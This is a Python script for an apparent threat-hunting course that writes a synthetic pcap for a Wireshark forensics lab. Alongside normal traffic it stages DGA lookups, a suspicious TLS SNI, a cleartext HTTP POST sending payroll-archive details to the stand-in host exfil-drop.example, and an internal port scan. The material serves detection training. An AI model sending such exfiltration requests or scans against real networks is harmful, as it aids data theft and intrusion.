#!/usr/bin/env python3
"""
Lesson 7 Lab PCAP Generator — Building a Custom SOC Forensics Profile
Emmanuel Corels Academy | Threat Hunting & Network Forensics with Wireshark

Generates lesson07_soc_workbench_lab.pcap (synthetic, self-contained enterprise capture):
- Normal baseline traffic: DNS lookups + HTTP GET + TLS ClientHello (SNI: updates.ubuntu.com)
- Threat 1 (DNS-Fail): NXDOMAIN (rcode == 3) DGA failures (dga-x92k1.invalid, dga-m74p9.invalid)
- Threat 2 (TLS-SNI): Suspicious TLS 1.2 ClientHello with SNI cdn-sync-update.example
- Threat 3 (HTTP-POST): Cleartext HTTP POST exfiltration to non-standard port 8080 (Host: exfil-drop.example)
- Threat 4 (SYN-NoACK & TCP RST): Internal port scan (ports 22, 445, 3389, 8080) with RST responses
"""
import struct, socket, os

PCAP_GLOBAL_HDR = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)

def mac_bytes(m):
    return bytes(int(x, 16) for x in m.split(":"))

def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack(f"!{len(data)//2}H", data))
    s = (s >> 16) + (s & 0xffff)
    s += s >> 16
    return (~s) & 0xffff

def eth_ipv4(src_mac, dst_mac, src_ip, dst_ip, proto, payload, ip_id=0x1234):
    total_len = 20 + len(payload)
    ver_ihl = 0x45
    hdr_wo_cs = struct.pack("!BBHHHBBH4s4s", ver_ihl, 0, total_len, ip_id, 0x4000, 64, proto, 0,
                            socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    cs = checksum(hdr_wo_cs)
    ip_hdr = struct.pack("!BBHHHBBH4s4s", ver_ihl, 0, total_len, ip_id, 0x4000, 64, proto, cs,
                         socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    eth = mac_bytes(dst_mac) + mac_bytes(src_mac) + struct.pack("!H", 0x0800)
    return eth + ip_hdr + payload

def udp_seg(src_ip, dst_ip, sport, dport, payload):
    ulen = 8 + len(payload)
    pseudo = struct.pack("!4s4sBBH", socket.inet_aton(src_ip), socket.inet_aton(dst_ip), 0, 17, ulen)
    hdr0 = struct.pack("!HHHH", sport, dport, ulen, 0)
    cs = checksum(pseudo + hdr0 + payload) or 0xffff
    return struct.pack("!HHHH", sport, dport, ulen, cs) + payload

def tcp_seg(src_ip, dst_ip, sport, dport, seq, ack, flags, payload=b"", win=64240):
    data_off = (5 << 4)
    hdr0 = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, data_off, flags, win, 0, 0)
    pseudo = struct.pack("!4s4sBBH", socket.inet_aton(src_ip), socket.inet_aton(dst_ip), 0, 6, len(hdr0) + len(payload))
    cs = checksum(pseudo + hdr0 + payload)
    hdr = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, data_off, flags, win, cs, 0)
    return hdr + payload

def encode_dns_name(name):
    out = b""
    for part in name.strip(".").split("."):
        b = part.encode()
        out += bytes([len(b)]) + b
    return out + b"\x00"

def dns_query(txid, qname, qtype=1):
    hdr = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    q = encode_dns_name(qname) + struct.pack("!HH", qtype, 1)
    return hdr + q

def dns_response(txid, qname, rcode=0, answer_ip=None):
    flags = 0x8180 | (rcode & 0x0f)
    ancount = 1 if (rcode == 0 and answer_ip) else 0
    hdr = struct.pack("!HHHHHH", txid, flags, 1, ancount, 0, 0)
    q = encode_dns_name(qname) + struct.pack("!HH", 1, 1)
    ans = b""
    if ancount:
        ans = struct.pack("!HHHIH", 0xc00c, 1, 1, 300, 4) + socket.inet_aton(answer_ip)
    return hdr + q + ans

def tls_client_hello(sni_host):
    host_b = sni_host.encode()
    # SNI extension (type 0x0000)
    sni_entry = struct.pack("!BH", 0, len(host_b)) + host_b
    sni_list = struct.pack("!H", len(sni_entry)) + sni_entry
    ext_sni = struct.pack("!HH", 0x0000, len(sni_list)) + sni_list
    extensions = struct.pack("!H", len(ext_sni)) + ext_sni
    ciphers = struct.pack("!HHH", 4, 0xc02f, 0x1301)  # TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256, TLS_AES_128_GCM_SHA256
    comp = b"\x01\x00"
    rand = bytes(range(32))
    body = struct.pack("!H", 0x0303) + rand + b"\x00" + ciphers + comp + extensions
    hs = struct.pack("!B", 1) + struct.pack("!I", len(body))[1:] + body
    rec = struct.pack("!BHH", 0x16, 0x0301, len(hs)) + hs
    return rec

def build_pcap(out_path):
    packets = []
    # Base timestamp: 2026-12-20 14:22:10.000000 UTC
    base_ts = 1797776530.0
    cur_t = base_ts
    ip_id = 1000

    WS_MAC = "00:1a:2b:3c:4d:10"   # Workstation 10.20.30.15
    GW_MAC = "00:1a:2b:3c:4d:01"   # Gateway / Router
    DNS_MAC = "00:1a:2b:3c:4d:53"  # Internal DNS 10.20.30.53
    SRV_MAC = "00:1a:2b:3c:4d:88"  # Internal Server 10.20.30.88

    WS_IP = "10.20.30.15"
    DNS_IP = "10.20.30.53"
    SRV_IP = "10.20.30.88"
    WEB_IP = "91.189.91.83"        # updates.ubuntu.com
    C2_TLS_IP = "198.51.100.44"    # cdn-sync-update.example
    EXFIL_IP = "203.0.113.77"      # exfil-drop.example:8080

    def add(dt, raw):
        nonlocal cur_t, ip_id
        cur_t += dt
        ip_id += 1
        sec = int(cur_t)
        usec = int((cur_t - sec) * 1_000_000)
        packets.append((sec, usec, raw))

    def add_tcp(dt, smac, dmac, sip, dip, sp, dp, seq, ack, flags, payload=b""):
        seg = tcp_seg(sip, dip, sp, dp, seq, ack, flags, payload)
        add(dt, eth_ipv4(smac, dmac, sip, dip, 6, seg, ip_id))

    def add_udp(dt, smac, dmac, sip, dip, sp, dp, payload):
        seg = udp_seg(sip, dip, sp, dp, payload)
        add(dt, eth_ipv4(smac, dmac, sip, dip, 17, seg, ip_id))

    # 1. Normal DNS + TLS ClientHello to updates.ubuntu.com
    add_udp(0.000, WS_MAC, DNS_MAC, WS_IP, DNS_IP, 51201, 53, dns_query(0x1001, "updates.ubuntu.com"))
    add_udp(0.014, DNS_MAC, WS_MAC, DNS_IP, WS_IP, 53, 51201, dns_response(0x1001, "updates.ubuntu.com", 0, WEB_IP))
    add_tcp(0.022, WS_MAC, GW_MAC, WS_IP, WEB_IP, 52010, 443, 1000, 0, 0x02)
    add_tcp(0.018, GW_MAC, WS_MAC, WEB_IP, WS_IP, 443, 52010, 2000, 1001, 0x12)
    add_tcp(0.003, WS_MAC, GW_MAC, WS_IP, WEB_IP, 52010, 443, 1001, 2001, 0x10)
    add_tcp(0.005, WS_MAC, GW_MAC, WS_IP, WEB_IP, 52010, 443, 1001, 2001, 0x18, tls_client_hello("updates.ubuntu.com"))
    add_tcp(0.019, GW_MAC, WS_MAC, WEB_IP, WS_IP, 443, 52010, 2001, 1001 + len(tls_client_hello("updates.ubuntu.com")), 0x10)

    # 2. Normal HTTP GET to intranet.corp.local
    add_udp(0.450, WS_MAC, DNS_MAC, WS_IP, DNS_IP, 51202, 53, dns_query(0x1002, "intranet.corp.local"))
    add_udp(0.008, DNS_MAC, WS_MAC, DNS_IP, WS_IP, 53, 51202, dns_response(0x1002, "intranet.corp.local", 0, SRV_IP))
    add_tcp(0.012, WS_MAC, SRV_MAC, WS_IP, SRV_IP, 52020, 80, 3000, 0, 0x02)
    add_tcp(0.004, SRV_MAC, WS_MAC, SRV_IP, WS_IP, 80, 52020, 4000, 3001, 0x12)
    add_tcp(0.002, WS_MAC, SRV_MAC, WS_IP, SRV_IP, 52020, 80, 3001, 4001, 0x10)
    http_get = b"GET /status HTTP/1.1\r\nHost: intranet.corp.local\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    add_tcp(0.004, WS_MAC, SRV_MAC, WS_IP, SRV_IP, 52020, 80, 3001, 4001, 0x18, http_get)
    http_200 = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK"
    add_tcp(0.009, SRV_MAC, WS_MAC, SRV_IP, WS_IP, 80, 52020, 4001, 3001 + len(http_get), 0x18, http_200)

    # 3. THREAT 1 — Suspicious DNS NXDOMAIN (DGA beacon failures)
    for idx, dom in enumerate(["dga-x92k1.invalid", "dga-m74p9.invalid", "dga-q38z4.invalid"]):
        sp = 51300 + idx
        tx = 0x2001 + idx
        add_udp(0.320, WS_MAC, DNS_MAC, WS_IP, DNS_IP, sp, 53, dns_query(tx, dom))
        add_udp(0.015, DNS_MAC, WS_MAC, DNS_IP, WS_IP, 53, sp, dns_response(tx, dom, rcode=3))

    # 4. THREAT 2 — Suspicious TLS ClientHello SNI: cdn-sync-update.example
    add_udp(0.280, WS_MAC, DNS_MAC, WS_IP, DNS_IP, 51310, 53, dns_query(0x2010, "cdn-sync-update.example"))
    add_udp(0.021, DNS_MAC, WS_MAC, DNS_IP, WS_IP, 53, 51310, dns_response(0x2010, "cdn-sync-update.example", 0, C2_TLS_IP))
    add_tcp(0.016, WS_MAC, GW_MAC, WS_IP, C2_TLS_IP, 52100, 443, 5000, 0, 0x02)
    add_tcp(0.031, GW_MAC, WS_MAC, C2_TLS_IP, WS_IP, 443, 52100, 6000, 5001, 0x12)
    add_tcp(0.003, WS_MAC, GW_MAC, WS_IP, C2_TLS_IP, 52100, 443, 5001, 6001, 0x10)
    ch_c2 = tls_client_hello("cdn-sync-update.example")
    add_tcp(0.006, WS_MAC, GW_MAC, WS_IP, C2_TLS_IP, 52100, 443, 5001, 6001, 0x18, ch_c2)
    add_tcp(0.025, GW_MAC, WS_MAC, C2_TLS_IP, WS_IP, 443, 52100, 6001, 5001 + len(ch_c2), 0x10)

    # 5. THREAT 3 — Cleartext HTTP POST to non-standard port 8080 (exfil-drop.example)
    add_udp(0.510, WS_MAC, DNS_MAC, WS_IP, DNS_IP, 51320, 53, dns_query(0x2020, "exfil-drop.example"))
    add_udp(0.019, DNS_MAC, WS_MAC, DNS_IP, WS_IP, 53, 51320, dns_response(0x2020, "exfil-drop.example", 0, EXFIL_IP))
    add_tcp(0.014, WS_MAC, GW_MAC, WS_IP, EXFIL_IP, 52200, 8080, 7000, 0, 0x02)
    add_tcp(0.028, GW_MAC, WS_MAC, EXFIL_IP, WS_IP, 8080, 52200, 8000, 7001, 0x12)
    add_tcp(0.002, WS_MAC, GW_MAC, WS_IP, EXFIL_IP, 52200, 8080, 7001, 8001, 0x10)
    body = b"host=FIN-WKS-15&user=jsmith&archive=payroll_q4.zip&bytes=482190"
    http_post = (
        f"POST /api/v1/upload HTTP/1.1\r\n"
        f"Host: exfil-drop.example:8080\r\n"
        f"User-Agent: curl/8.5.0\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n\r\n"
    ).encode() + body
    add_tcp(0.005, WS_MAC, GW_MAC, WS_IP, EXFIL_IP, 52200, 8080, 7001, 8001, 0x18, http_post)
    http_202 = b"HTTP/1.1 202 Accepted\r\nContent-Length: 6\r\n\r\nSTORED"
    add_tcp(0.033, GW_MAC, WS_MAC, EXFIL_IP, WS_IP, 8080, 52200, 8001, 7001 + len(http_post), 0x18, http_202)

    # 6. THREAT 4 — Internal Lateral Port Scan (SYN-NoACK + TCP RST responses)
    for idx, dport in enumerate([22, 445, 3389, 8080]):
        sp = 53000 + idx
        add_tcp(0.045, WS_MAC, SRV_MAC, WS_IP, SRV_IP, sp, dport, 9000 + idx * 100, 0, 0x02)
        if dport in (22, 3389, 8080):
            add_tcp(0.003, SRV_MAC, WS_MAC, SRV_IP, WS_IP, dport, sp, 0, 9001 + idx * 100, 0x14)  # RST,ACK

    with open(out_path, "wb") as f:
        f.write(PCAP_GLOBAL_HDR)
        for sec, usec, raw in packets:
            f.write(struct.pack("<IIII", sec, usec, len(raw), len(raw)))
            f.write(raw)
    print(f"Generated {out_path} with {len(packets)} packets ({os.path.getsize(out_path)} bytes)")

if __name__ == "__main__":
    out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lesson07_soc_workbench_lab.pcap")
    build_pcap(out)
